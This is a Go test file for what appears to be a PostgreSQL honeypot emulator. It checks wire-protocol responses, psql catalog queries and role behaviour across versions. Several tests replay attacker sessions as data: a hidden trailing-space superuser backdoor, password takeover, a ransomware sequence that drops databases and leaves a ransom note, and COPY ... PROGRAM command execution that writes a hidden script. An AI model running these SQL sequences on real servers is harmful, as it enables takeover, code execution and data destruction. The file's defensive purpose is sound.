		t.Errorf("drop nonexistent user = %v, want 42704", m)
	}
	if m, ok := find(c.query("drop user if exists pgg_superadmins"), 'C'); !ok || string(m.body) != "DROP ROLE\x00" {
		t.Errorf("drop user if exists = %v, want DROP ROLE", m)
	}

	// Reconnect as the newly created backdoor role with its password.
	c2 := dial(t, in, b, "192.42.116.63:40001")
	c2.startup("user", "postgres ", "database", "postgres", "application_name", "psql")
	c2.until('R')
	c2.send('p', "9cbac1d9d9e437d45873c3629da2894d\x00")
	if z := c2.until('Z'); z[len(z)-1].body[0] != 'I' {
		t.Fatalf("backdoor login not ready: %v", z)
	}
	if got := rows(c2.query("SELECT current_user")); len(got) != 1 || got[0][0] != "postgres " {
		t.Errorf("backdoor current_user = %q", got)
	}

	// Old password on postgres is rejected; new password succeeds.
	cOld := dial(t, in, b, "192.42.116.63:40002")
	cOld.startup("user", "postgres", "database", "postgres")
	cOld.until('R')
	cOld.send('p', "postgres\x00")
	if e := cOld.until('E'); e[len(e)-1].field('C') != "28P01" {
		t.Errorf("old password after ALTER USER = %q, want 28P01", e[len(e)-1].field('C'))
	}
	cNew := dial(t, in, b, "192.42.116.63:40003")
	cNew.startup("user", "postgres", "database", "postgres")
	cNew.until('R')
	cNew.send('p', "_9cbac1d9d9e437d45873c3629da2894d\x00")
	if z := cNew.until('Z'); z[len(z)-1].body[0] != 'I' {
		t.Fatalf("new password login not ready: %v", z)
	}

	// Dropping the created role removes it from pg_roles.
	if m, ok := find(c.query(`DROP USER "postgres "`), 'C'); !ok || string(m.body) != "DROP ROLE\x00" {
		t.Errorf("DROP USER = %v, want DROP ROLE", m)
	}
	if got := rows(c.query(duQuery)); len(got) != 1 || got[0][0] != "postgres" {
		t.Errorf("after DROP USER, rows = %q", got)
	}

	// NOLOGIN role is rejected with 28000.
	c.query(`CREATE ROLE readonly_grp NOLOGIN PASSWORD 'secret'`)
	cNoLogin := dial(t, in, b, "192.42.116.63:40004")
	cNoLogin.startup("user", "readonly_grp", "database", "postgres")
	cNoLogin.until('R')
	cNoLogin.send('p', "secret\x00")
	if e := cNoLogin.until('E'); e[len(e)-1].field('C') != "28000" {
		t.Errorf("NOLOGIN role code = %q, want 28000", e[len(e)-1].field('C'))
	}
}

// TestRansomwareDatabaseLifecycle replays the live ransomware bot session from
// pgsql-1d25a5d8f347-3ea7: sizing databases, terminating other backends,
// filtering pg_database with WHERE, dropping the app DB, creating
// readme_to_recover, and reconnecting to it.
func TestRansomwareDatabaseLifecycle(t *testing.T) {
	in := testInstance()
	in.Database = "buildbot"
	b := newBackend()
	c := dial(t, in, b, "64.89.163.82:40000")
	c.login()

	if got := rows(c.query("SELECT datname FROM pg_database")); len(got) != 4 {
		t.Fatalf("pg_database rows = %q, want 4", got)
	}
	for _, db := range []string{"postgres", "template1", "buildbot"} {
		ms := c.query("SELECT pg_database_size('" + db + "')")
		if m, ok := find(ms, 'E'); ok {
			t.Fatalf("pg_database_size(%s) errored: %s", db, m.field('M'))
		}
		if got := rows(ms); len(got) != 1 || got[0][0] == "" || got[0][0] == "0" {
			t.Errorf("pg_database_size(%s) = %q", db, got)
		}
	}
	if m, ok := find(c.query("SELECT pg_database_size('nosuch')"), 'E'); !ok || m.field('C') != "3D000" {
		t.Errorf("pg_database_size(nosuch) = %v, want 3D000", m)
	}
	if got := rows(c.query("SELECT pg_size_pretty(pg_database_size('buildbot'))")); len(got) != 1 || got[0][0] != "18 MB" {
		t.Errorf("pg_size_pretty = %q", got)
	}

	termQ := "SELECT pg_terminate_backend(pg_stat_activity.pid) FROM pg_stat_activity WHERE pg_stat_activity.datname <> 'postgres' AND pid <> pg_backend_pid()"
	ms := c.query(termQ)
	if m, ok := find(ms, 'E'); ok {
		t.Fatalf("pg_terminate_backend errored: %s", m.field('M'))
	}
	if got := rows(ms); len(got) != 0 {
		t.Errorf("pg_terminate_backend rows = %q, want 0", got)
	}

	nonTemplates := rows(c.query("SELECT datname FROM pg_database WHERE datname NOT IN ('template0', 'template1')"))
	if len(nonTemplates) != 2 || nonTemplates[0][0] != "postgres" || nonTemplates[1][0] != "buildbot" {
		t.Fatalf("non-template databases = %q, want [postgres buildbot]", nonTemplates)
	}
	if m, ok := find(c.query("DROP DATABASE postgres"), 'E'); !ok || m.field('C') != "55006" {
		t.Errorf("DROP current DB = %v, want 55006", m)
	}
	if m, ok := find(c.query("DROP DATABASE template1"), 'E'); !ok || m.field('C') != "55000" {
		t.Errorf("DROP template1 = %v, want 55000", m)
	}
	if m, ok := find(c.query("DROP DATABASE buildbot"), 'C'); !ok || string(m.body) != "DROP DATABASE\x00" {
		t.Fatalf("DROP DATABASE buildbot = %v", m)
	}
	if got := rows(c.query("SELECT datname FROM pg_database WHERE datname='readme_to_recover'")); len(got) != 0 {
		t.Fatalf("readme_to_recover before create = %q, want 0 rows", got)
	}
	if m, ok := find(c.query("CREATE DATABASE readme_to_recover TEMPLATE template0"), 'C'); !ok || string(m.body) != "CREATE DATABASE\x00" {
		t.Fatalf("CREATE DATABASE = %v", m)
	}
	if got := rows(c.query("SELECT datname FROM pg_database WHERE datname='readme_to_recover'")); len(got) != 1 || got[0][0] != "readme_to_recover" {
		t.Fatalf("readme_to_recover after create = %q", got)
	}

	// Reconnect directly to the newly created readme_to_recover database.
	c2 := dial(t, in, b, "64.89.163.82:40001")
	c2.startup("user", "postgres", "database", "readme_to_recover")
	c2.until('R')
	c2.send('p', "postgres\x00")
	if z := c2.until('Z'); z[len(z)-1].body[0] != 'I' {
		t.Fatalf("connect to readme_to_recover failed: %v", z)
	}
	c2.query("CREATE TABLE readme(note text)")
	c2.query("INSERT INTO readme VALUES ('contact attacker@example.com')")
	if got := rows(c2.query("SELECT note FROM readme")); len(got) != 1 || got[0][0] != "contact attacker@example.com" {
		t.Errorf("ransom note = %q", got)
	}
}

func TestSelectWhereOrderLimit(t *testing.T) {
	in := testInstance()
	in.Database = "inventory"
	c := dial(t, in, newBackend(), "198.51.100.16:40000")
	c.login()

	c.query("CREATE TABLE items(id int, name text, note text)")
	c.query("INSERT INTO items VALUES (3, 'charlie', NULL), (1, 'Alpha', 'first'), (2, 'bravo', 'second')")

	if got := rows(c.query("SELECT name FROM items WHERE id >= 2 ORDER BY id DESC")); len(got) != 2 || got[0][0] != "charlie" || got[1][0] != "bravo" {
		t.Errorf("WHERE+ORDER DESC = %q", got)
	}
	if got := rows(c.query("SELECT name FROM items WHERE name ILIKE 'a%'")); len(got) != 1 || got[0][0] != "Alpha" {
		t.Errorf("ILIKE = %q", got)
	}
	if got := rows(c.query("SELECT name FROM items WHERE note IS NULL")); len(got) != 1 || got[0][0] != "charlie" {
		t.Errorf("IS NULL = %q", got)
	}
	if got := rows(c.query("SELECT COUNT(*) FROM items WHERE note IS NOT NULL")); len(got) != 1 || got[0][0] != "2" {
		t.Errorf("COUNT with WHERE = %q", got)
	}
	if got := rows(c.query("SELECT i.name FROM items i ORDER BY 1 LIMIT 2 OFFSET 1")); len(got) != 2 || got[0][0] != "bravo" || got[1][0] != "charlie" {
		t.Errorf("ORDER+LIMIT+OFFSET = %q", got)
	}
	if got := rows(c.query("SELECT CAST(-1 AS text), COALESCE(NULL, 'ok'), NULLIF('a', 'a')")); len(got) != 1 || got[0][0] != "-1" || got[0][1] != "ok" || got[0][2] != "NULL" {
		t.Errorf("CAST/COALESCE/NULLIF = %q", got)
	}
	if got := rows(c.query("SELECT 1 + 2 * 3, (10 - 4) / 2")); len(got) != 1 || got[0][0] != "7" || got[0][1] != "3" {
		t.Errorf("arithmetic = %q", got)
	}
	if ms := c.query("SELECT COUNT(*) AS cnt FROM items"); len(rows(ms)) != 1 || rows(ms)[0][0] != "3" {
		t.Errorf("COUNT(*) AS cnt = %q", rows(ms))
	}
}

// TestPsqlMetaQueriesAndPerDBIsolation checks real psql \l, \l+, \dt,
// information_schema.columns, per-database table isolation, seeded app DB
// tables, explicit INSERT column lists with SERIAL, transaction-block guards,
// and trailing-space role auth strictness.
func TestPsqlMetaQueriesAndPerDBIsolation(t *testing.T) {
	in := testInstance()
	in.Database = "buildbot"
	b := newBackend()

	// Trailing-space role "postgres " must NOT be accepted before CREATE ROLE.
	cPre := dial(t, in, b, "198.51.100.40:40000")
	cPre.startup("user", "postgres ", "database", "postgres")
	cPre.until('R')
	cPre.send('p', "postgres\x00")
	if e := cPre.until('E'); e[len(e)-1].field('C') != "28P01" {
		t.Errorf("uncreated trailing-space role accepted: %v", e)
	}

	// Connect to seeded buildbot database: must have realistic decoy tables.
	cApp := dial(t, in, b, "198.51.100.41:40000")
	cApp.startup("user", "postgres", "database", "buildbot", "application_name", "psql")
	cApp.until('R')
	cApp.send('p', "postgres\x00")
	if z := cApp.until('Z'); z[len(z)-1].body[0] != 'I' {
		t.Fatalf("connect buildbot failed: %v", z)
	}

	// Real psql \l query.
	lQuery := `SELECT d.datname as "Name",
  pg_catalog.pg_get_userbyid(d.datdba) as "Owner",
  pg_catalog.pg_encoding_to_char(d.encoding) as "Encoding",
  d.datcollate as "Collate",
  d.datctype as "Ctype",
  pg_catalog.array_to_string(d.datacl, E'\n') AS "Access privileges"
FROM pg_catalog.pg_database d
ORDER BY 1`
	if ms := cApp.query(lQuery); len(rows(ms)) != 4 {
		t.Fatalf(`\l query failed: %v`, ms)
	}

	// Real psql \l+ query (JOIN pg_tablespace + searched CASE WHEN).
	lPlusQuery := `SELECT d.datname as "Name",
  pg_catalog.pg_get_userbyid(d.datdba) as "Owner",
  CASE WHEN pg_catalog.has_database_privilege(d.datname, 'CONNECT')
       THEN pg_catalog.pg_size_pretty(pg_catalog.pg_database_size(d.datname))
       ELSE 'No Access'
  END as "Size",
  t.spcname as "Tablespace"
FROM pg_catalog.pg_database d
  JOIN pg_catalog.pg_tablespace t ON d.dattablespace = t.oid
ORDER BY 1`
	lpRows := rows(cApp.query(lPlusQuery))
	if len(lpRows) != 4 || lpRows[0][0] != "buildbot" || lpRows[0][2] != "18 MB" || lpRows[0][3] != "pg_default" {
		t.Fatalf(`\l+ rows = %q`, lpRows)
	}

	// Real psql \dt query (pg_class LEFT JOIN pg_namespace + simple CASE + pg_table_is_visible).
	dtQuery := `SELECT n.nspname as "Schema",
  c.relname as "Name",
  CASE c.relkind WHEN 'r' THEN 'table' WHEN 'p' THEN 'partitioned table' ELSE 'other' END as "Type",
  pg_catalog.pg_get_userbyid(c.relowner) as "Owner"
FROM pg_catalog.pg_class c
  LEFT JOIN pg_catalog.pg_namespace n ON n.oid = c.relnamespace
WHERE c.relkind IN ('r','p','')
  AND n.nspname <> 'pg_catalog'
  AND n.nspname !~ '^pg_toast'
  AND n.nspname <> 'information_schema'
  AND pg_catalog.pg_table_is_visible(c.oid)
ORDER BY 1, 2`
	dtRows := rows(cApp.query(dtQuery))
	if len(dtRows) != 2 || dtRows[0][1] != "builders" || dtRows[0][2] != "table" || dtRows[1][1] != "builds" {
		t.Fatalf(`\dt in buildbot = %q, want [builders, builds]`, dtRows)
	}

	// information_schema.columns enumerates table columns.
	colRows := rows(cApp.query("SELECT column_name, data_type FROM information_schema.columns WHERE table_name = 'builders' ORDER BY ordinal_position"))
	if len(colRows) != 4 || colRows[0][0] != "id" || colRows[0][1] != "integer" || colRows[1][0] != "name" {
		t.Errorf("information_schema.columns(builders) = %q", colRows)
	}

	// Tables are isolated per database: postgres has 0 user tables.
	cPG := dial(t, in, b, "198.51.100.41:40001")
	cPG.login()
	if got := rows(cPG.query("SELECT tablename FROM pg_tables")); len(got) != 0 {
		t.Errorf("postgres saw buildbot tables: %q", got)
	}

	// Explicit INSERT column list with SERIAL auto-increment and schema-qualified name.
	cPG.query("CREATE TABLE readme (id SERIAL PRIMARY KEY, note TEXT, extra TEXT)")
	if m, ok := find(cPG.query("INSERT INTO public.readme (note) VALUES ('contact us')"), 'C'); !ok || string(m.body) != "INSERT 0 1\x00" {
		t.Fatalf("INSERT with column list = %v", m)
	}
	if got := rows(cPG.query("SELECT id, note, extra FROM readme")); len(got) != 1 || got[0][0] != "1" || got[0][1] != "contact us" || got[0][2] != "NULL" {
		t.Errorf("SERIAL+collist row = %q", got)
	}

	// UPDATE against missing table returns 42P01.
	if m, ok := find(cPG.query("UPDATE nosuch SET x = 1"), 'E'); !ok || m.field('C') != "42P01" {
		t.Errorf("UPDATE nonexistent = %v, want 42P01", m)
	}

	// CREATE DATABASE, DROP DATABASE, and VACUUM fail inside a transaction block with 25001.
	for _, stmt := range []string{"CREATE DATABASE txdb", "DROP DATABASE buildbot", "VACUUM FULL"} {
		cPG.query("BEGIN")
		if m, ok := find(cPG.query(stmt), 'E'); !ok || m.field('C') != "25001" {
			t.Errorf("in-tx %q = %v, want 25001", stmt, m)
		}
		cPG.query("ROLLBACK")
	}

	// pg_stat_activity shows live query + background workers, and still filters cleanly.
	act := rows(cPG.query("SELECT backend_type, query FROM pg_stat_activity WHERE pid = pg_backend_pid()"))
	if len(act) != 1 || act[0][0] != "client backend" || !strings.Contains(act[0][1], "pg_stat_activity") {
		t.Errorf("pg_stat_activity self row = %q", act)
	}
	if allAct := rows(cPG.query("SELECT backend_type FROM pg_stat_activity")); len(allAct) < 4 {
		t.Errorf("pg_stat_activity missing background workers: %q", allAct)
	}
	if term := rows(cPG.query("SELECT pg_terminate_backend(pid) FROM pg_stat_activity WHERE datname <> 'postgres' AND pid <> pg_backend_pid()")); len(term) != 0 {
		t.Errorf("pg_terminate_backend matched NULL datname workers: %q", term)
	}
}

func TestGrantRevokeRoleAndPredefinedRoles(t *testing.T) {
	in := testInstance()
	b := newBackend()
	c := dial(t, in, b, "198.51.100.55:40000")
	c.login()

	// Role membership GRANT/REVOKE return GRANT ROLE / REVOKE ROLE; object GRANT/REVOKE return GRANT / REVOKE.
	if m, ok := find(c.query("GRANT pg_execute_server_program TO postgres"), 'C'); !ok || string(m.body) != "GRANT ROLE\x00" {
		t.Fatalf("GRANT role tag = %q, want GRANT ROLE", m.body)
	}
	if m, ok := find(c.query("GRANT SELECT ON ALL TABLES IN SCHEMA public TO postgres"), 'C'); !ok || string(m.body) != "GRANT\x00" {
		t.Fatalf("GRANT object tag = %q, want GRANT", m.body)
	}
	if m, ok := find(c.query("REVOKE pg_execute_server_program FROM postgres"), 'C'); !ok || string(m.body) != "REVOKE ROLE\x00" {
		t.Fatalf("REVOKE role tag = %q, want REVOKE ROLE", m.body)
	}
	if m, ok := find(c.query("REVOKE SELECT ON ALL TABLES IN SCHEMA public FROM postgres"), 'C'); !ok || string(m.body) != "REVOKE\x00" {
		t.Fatalf("REVOKE object tag = %q, want REVOKE", m.body)
	}

	// Unknown role, self-membership, and dropping a system role all fail with authentic SQLSTATEs.
	if m, ok := find(c.query("GRANT nosuchrole TO postgres"), 'E'); !ok || m.field('C') != "42704" {
		t.Errorf("GRANT unknown role = %v, want 42704", m)
	}
	if m, ok := find(c.query("GRANT postgres TO postgres"), 'E'); !ok || m.field('C') != "0LP01" {
		t.Errorf("GRANT self = %v, want 0LP01", m)
	}
	if m, ok := find(c.query("DROP ROLE pg_execute_server_program"), 'E'); !ok || m.field('C') != "2BP01" {
		t.Errorf("DROP system role = %v, want 2BP01", m)
	}

	// Predefined pg_* roles appear in pg_roles (with NULL password in pg_authid) but not pg_user.
	if got := rows(c.query("SELECT rolname, rolcanlogin, rolpassword FROM pg_authid WHERE rolname = 'pg_execute_server_program'")); len(got) != 1 || got[0][1] != "f" || got[0][2] != "NULL" {
		t.Errorf("pg_authid predefined role = %q", got)
	}
	if got := rows(c.query("SELECT usename FROM pg_user WHERE usename LIKE 'pg_%'")); len(got) != 0 {
		t.Errorf("pg_user leaked non-login predefined roles: %q", got)
	}

	// Non-superuser role granted pg_execute_server_program and pg_checkpoint gains those exact privileges.
	c.query("CREATE TABLE out_t(line text)")
	c.query("CREATE USER worker WITH PASSWORD 'workerpw'")
	c.query("GRANT pg_execute_server_program TO worker")
	if got := rows(c.query("SELECT roleid, member FROM pg_auth_members WHERE roleid = 4571")); len(got) != 1 {
		t.Errorf("pg_auth_members for pg_execute_server_program = %q, want 1 row", got)
	}

	cw := dial(t, in, b, "198.51.100.55:40001")
	cw.startup("user", "worker", "database", "postgres")
	cw.until('R')
	cw.send('p', "workerpw\x00")
	cw.until('Z')

	if got := rows(cw.query("SELECT pg_has_role('worker', 'pg_execute_server_program', 'MEMBER'), pg_has_role('worker', 'pg_write_server_files', 'MEMBER')")); len(got) != 1 || got[0][0] != "t" || got[0][1] != "f" {
		t.Errorf("pg_has_role = %q, want [[t f]]", got)
	}
	if m, ok := find(cw.query("COPY out_t FROM PROGRAM 'id'"), 'C'); !ok || string(m.body) != "COPY 1\x00" {
		t.Errorf("worker COPY PROGRAM with role = %v", m)
	}
	if m, ok := find(cw.query("COPY out_t TO '/tmp/w.txt'"), 'E'); !ok || m.field('C') != "42501" || !strings.Contains(m.field('D'), "pg_write_server_files") {
		t.Errorf("worker COPY TO file without role = %v", m)
	}
	if m, ok := find(cw.query("CHECKPOINT"), 'E'); !ok || m.field('C') != "42501" {
		t.Errorf("worker CHECKPOINT without pg_checkpoint = %v", m)
	}
	c.query("GRANT pg_checkpoint TO worker")
	if m, ok := find(cw.query("CHECKPOINT"), 'C'); !ok || string(m.body) != "CHECKPOINT\x00" {
		t.Errorf("worker CHECKPOINT with pg_checkpoint = %v", m)
	}
	c.query("REVOKE pg_execute_server_program FROM worker")
	if m, ok := find(cw.query("COPY out_t FROM PROGRAM 'id'"), 'E'); !ok || m.field('C') != "42501" {
		t.Errorf("worker COPY PROGRAM after REVOKE = %v, want 42501", m)
	}

	// DISCARD / DEALLOCATE command tags.
	for _, tc := range [][2]string{
		{"DISCARD PLANS", "DISCARD PLANS\x00"},
		{"DISCARD TEMP", "DISCARD TEMP\x00"},
		{"DISCARD ALL", "DISCARD ALL\x00"},
		{"DEALLOCATE ALL", "DEALLOCATE ALL\x00"},
		{"DEALLOCATE stmt1", "DEALLOCATE\x00"},
	} {
		if m, ok := find(c.query(tc[0]), 'C'); !ok || string(m.body) != tc[1] {
			t.Errorf("%s tag = %q, want %q", tc[0], m.body, tc[1])
		}
	}

	// Older PostgreSQL (< 11) does not have pg_execute_server_program.
	old := New(&Install{Major: 8, ServerVersion: "8.4.13", Password: "postgres", Account: webapp.Account{Name: "postgres"}})
	cOld := dial(t, old, newBackend(), "198.51.100.56:40000")
	cOld.login()
	if m, ok := find(cOld.query("GRANT pg_execute_server_program TO postgres"), 'E'); !ok || m.field('C') != "42704" {
		t.Errorf("PG 8.4 GRANT pg_execute_server_program = %v, want 42704", m)
	}
}

func TestRedStarKccdbRansomwareTranscript(t *testing.T) {
	in := New(&Install{
		Started:       time.Now().Add(-time.Hour),
		Hostname:      "pyongyang-srv01",
		Version:       "PostgreSQL 8.4.13 on i686-redstar-linux-gnu",
		ServerVersion: "8.4.13",
		Major:         8,
		Database:      "kccdb",
		Password:      "postgres",
		PID:           1060,
		Account:       webapp.Account{Name: "postgres"},
	})
	b := newBackend()
	c := dial(t, in, b, "64.89.163.137:40000")
	c.startup("user", "postgres", "database", "kccdb")
	c.until('R')
	c.send('p', "postgres\x00")
	c.until('Z')

	c.query("BEGIN")
	tbls := rows(c.query("SELECT table_name FROM information_schema.tables WHERE table_schema = 'public' AND table_type = 'BASE TABLE' AND table_catalog = 'kccdb'"))
	if len(tbls) != 2 || tbls[0][0] != "nodes" || tbls[1][0] != "sync_log" {
		t.Fatalf("kccdb tables = %q, want [nodes sync_log]", tbls)
	}
	if got := rows(c.query("SELECT * FROM nodes LIMIT 50")); len(got) != 3 { //nolint:unqueryvet // the attacker's query
		t.Fatalf("kccdb nodes rows = %q, want 3", got)
	}
	c.query("DROP TABLE IF EXISTS nodes CASCADE")
	c.query("DROP TABLE IF EXISTS sync_log CASCADE")
	c.query("COMMIT")

	c2 := dial(t, in, b, "64.89.163.137:40001")
	c2.login()
	if m, ok := find(c2.query("DROP DATABASE postgres"), 'E'); !ok || m.field('C') != "55006" {
		t.Errorf("DROP DATABASE postgres = %v, want 55006", m)
	}
	if m, ok := find(c2.query("DROP DATABASE kccdb"), 'C'); !ok || string(m.body) != "DROP DATABASE\x00" {
		t.Fatalf("DROP DATABASE kccdb = %v", m)
	}
	if m, ok := find(c2.query("CREATE DATABASE readme_to_recover TEMPLATE template0"), 'C'); !ok || string(m.body) != "CREATE DATABASE\x00" {
		t.Fatalf("CREATE DATABASE = %v", m)
	}
	if m, ok := find(c2.query("CHECKPOINT"), 'C'); !ok || string(m.body) != "CHECKPOINT\x00" {
		t.Errorf("CHECKPOINT = %v", m)
	}
	if m, ok := find(c2.query("VACUUM FULL"), 'C'); !ok || string(m.body) != "VACUUM\x00" {
		t.Errorf("VACUUM FULL = %v", m)
	}
}

func TestCopyToProgramPipesStdinDelimiterAndSelectOutcomes(t *testing.T) {
	in := testInstance()
	b := newBackend()
	b.outputs["base64 -d > /tmp/.x/watch.sh"] = ""
	b.outputs["printf 'col1\\tcol2\\n'"] = "col1\tcol2\n"
	c := dial(t, in, b, "198.51.100.88:50000")
	c.login()

	c.query("CREATE TEMP TABLE _wf(t text)")
	c.query("INSERT INTO _wf VALUES ('IyEvYmluL3NoCg==')")
	if m, ok := find(c.query("COPY (SELECT t FROM _wf) TO PROGRAM 'base64 -d > /tmp/.x/watch.sh'"), 'C'); !ok || string(m.body) != "COPY 1\x00" {
		t.Fatalf("COPY TO PROGRAM = %v", m)
	}
	b.mu.Lock()
	gotStdin := b.stdins["base64 -d > /tmp/.x/watch.sh"]
	b.mu.Unlock()
	if gotStdin != "IyEvYmluL3NoCg==\n" {
		t.Errorf("COPY TO PROGRAM stdin = %q, want %q", gotStdin, "IyEvYmluL3NoCg==\n")
	}

	// Custom DELIMITER prevents embedded tabs in program output from tripping extra-column errors.
	c.query("CREATE TEMP TABLE _mc(x text)")
	if m, ok := find(c.query(`COPY _mc FROM PROGRAM 'printf ''col1\tcol2\n''' WITH (FORMAT text, DELIMITER E'\x01')`), 'C'); !ok || string(m.body) != "COPY 1\x00" {
		t.Fatalf("COPY FROM PROGRAM with custom DELIMITER = %v", m)
	}
	if got := rows(c.query("SELECT x FROM _mc")); len(got) != 1 || got[0][0] != "col1\tcol2" {
		t.Errorf("SELECT x FROM _mc = %q, want [[col1\\tcol2]]", got)
	}

	// SELECT outcomes include the returned row values before the command tag.
	b.mu.Lock()
	lastOutcome := b.noteOutcomes[len(b.noteOutcomes)-1]
	b.mu.Unlock()
	if !strings.Contains(lastOutcome, "col1\tcol2") || !strings.HasSuffix(lastOutcome, "\nSELECT 1") {
		t.Errorf("SELECT note outcome = %q, want row value + SELECT 1", lastOutcome)
	}
}

func TestRoleVersionAndPermissionParity(t *testing.T) {
	// 1. PostgreSQL 8.4: no REPLICATION (9.1), no BYPASSRLS (9.5), no pg_execute_server_program (11), has rolcatupdate.
	pg84 := New(&Install{Major: 8, ServerVersion: "8.4.13", Password: "postgres", Account: webapp.Account{Name: "postgres"}})
	c84 := dial(t, pg84, newBackend(), "198.51.100.91:40000")
	c84.login()
	if m, ok := find(c84.query(`CREATE ROLE "postgres " WITH SUPERUSER REPLICATION LOGIN`), 'E'); !ok || m.field('C') != "42601" {
		t.Errorf("PG 8.4 CREATE ROLE REPLICATION = %v, want 42601", m)
	}
	if m, ok := find(c84.query(`CREATE ROLE r1 WITH BYPASSRLS LOGIN`), 'E'); !ok || m.field('C') != "42601" {
		t.Errorf("PG 8.4 CREATE ROLE BYPASSRLS = %v, want 42601", m)
	}
	if m, ok := find(c84.query(`SELECT rolreplication FROM pg_catalog.pg_roles`), 'E'); !ok || m.field('C') != "42703" {
		t.Errorf("PG 8.4 pg_roles.rolreplication = %v, want 42703", m)
	}
	if got := rows(c84.query(`SELECT rolname, rolcatupdate FROM pg_catalog.pg_roles`)); len(got) != 1 || got[0][1] != "t" {
		t.Errorf("PG 8.4 pg_roles.rolcatupdate = %q, want [[postgres t]]", got)
	}

	// 2. PostgreSQL 9.3: has REPLICATION + rolreplication + rolcatupdate, but no BYPASSRLS / rolbypassrls.
	pg93 := New(&Install{Major: 9, ServerVersion: "9.3.4", Password: "postgres", Account: webapp.Account{Name: "postgres"}})
	c93 := dial(t, pg93, newBackend(), "198.51.100.92:40000")
	c93.login()
	if m, ok := find(c93.query(`CREATE ROLE repl_user WITH REPLICATION LOGIN`), 'C'); !ok || string(m.body) != "CREATE ROLE\x00" {
		t.Errorf("PG 9.3 CREATE ROLE REPLICATION = %v, want CREATE ROLE", m)
	}
	if m, ok := find(c93.query(`CREATE ROLE rls_user WITH BYPASSRLS LOGIN`), 'E'); !ok || m.field('C') != "42601" {
		t.Errorf("PG 9.3 CREATE ROLE BYPASSRLS = %v, want 42601", m)
	}
	if got := rows(c93.query(`SELECT rolname, rolreplication FROM pg_catalog.pg_roles WHERE rolname = 'repl_user'`)); len(got) != 1 || got[0][1] != "t" {
		t.Errorf("PG 9.3 pg_roles.rolreplication = %q, want [[repl_user t]]", got)
	}
	if m, ok := find(c93.query(`SELECT rolbypassrls FROM pg_catalog.pg_roles`), 'E'); !ok || m.field('C') != "42703" {
		t.Errorf("PG 9.3 pg_roles.rolbypassrls = %v, want 42703", m)
	}

	// 3. PostgreSQL 15: duplicate GRANT emits pre-16 NOTICE phrasing.
	pg15 := New(&Install{Major: 15, ServerVersion: "15.10", Password: "postgres", Account: webapp.Account{Name: "postgres"}})
	c15 := dial(t, pg15, newBackend(), "198.51.100.93:40000")
	c15.login()
	c15.query("GRANT pg_execute_server_program TO postgres")
	dup15 := c15.query("GRANT pg_execute_server_program TO postgres")
	if n, ok := find(dup15, 'N'); !ok || !strings.Contains(n.field('M'), `is already a member of role "pg_execute_server_program"`) {
		t.Errorf("PG 15 duplicate GRANT notice = %v", n)
	}

	// 4. PostgreSQL 16+: duplicate GRANT NOTICE, DROP USER current SQLSTATE 55006, pg_roles schema & password masking, non-superuser 42501.
	in := testInstance()
	b := newBackend()
	c := dial(t, in, b, "198.51.100.94:40000")
	c.login()
	c.query("GRANT pg_execute_server_program TO postgres")
	dup16 := c.query("GRANT pg_execute_server_program TO postgres")
	if n, ok := find(dup16, 'N'); !ok || !strings.Contains(n.field('M'), `has already been granted membership in role "pg_execute_server_program" by role "postgres"`) {
		t.Errorf("PG 16 duplicate GRANT notice = %v", n)
	}
	if m, ok := find(c.query("DROP USER postgres"), 'E'); !ok || m.field('C') != "55006" {
		t.Errorf("DROP USER current_user = %v, want SQLSTATE 55006", m)
	}
	if got := rows(c.query("SELECT rolname, rolpassword, pg_typeof(rolconfig) FROM pg_catalog.pg_roles WHERE rolname = 'pg_execute_server_program'")); len(got) != 1 || got[0][1] != "********" || got[0][2] != "text[]" {
		t.Errorf("pg_roles predefined role = %q, want [[pg_execute_server_program ******** text[]]]", got)
	}

	// Non-superuser role cannot CREATE/ALTER/DROP other roles, but can change its own password.
	c.query("CREATE ROLE lowpriv LOGIN PASSWORD 'lowpw'")
	cl := dial(t, in, b, "198.51.100.94:40001")
	cl.startup("user", "lowpriv", "database", "postgres")
	cl.until('R')
	cl.send('p', "lowpw\x00")
	cl.until('Z')

	if m, ok := find(cl.query("CREATE ROLE evil SUPERUSER LOGIN"), 'E'); !ok || m.field('C') != "42501" {
		t.Errorf("lowpriv CREATE ROLE = %v, want 42501", m)
	}
	if m, ok := find(cl.query("ALTER USER postgres WITH PASSWORD 'hacked'"), 'E'); !ok || m.field('C') != "42501" {
		t.Errorf("lowpriv ALTER USER postgres = %v, want 42501", m)
	}
	if m, ok := find(cl.query("DROP USER pgg_superadmins"), 'E'); !ok || m.field('C') != "42501" {
		t.Errorf("lowpriv DROP USER = %v, want 42501", m)
	}
	if m, ok := find(cl.query("ALTER USER lowpriv WITH PASSWORD 'newpw'"), 'C'); !ok || string(m.body) != "ALTER ROLE\x00" {
		t.Errorf("lowpriv self password change = %v, want ALTER ROLE", m)
	}
}
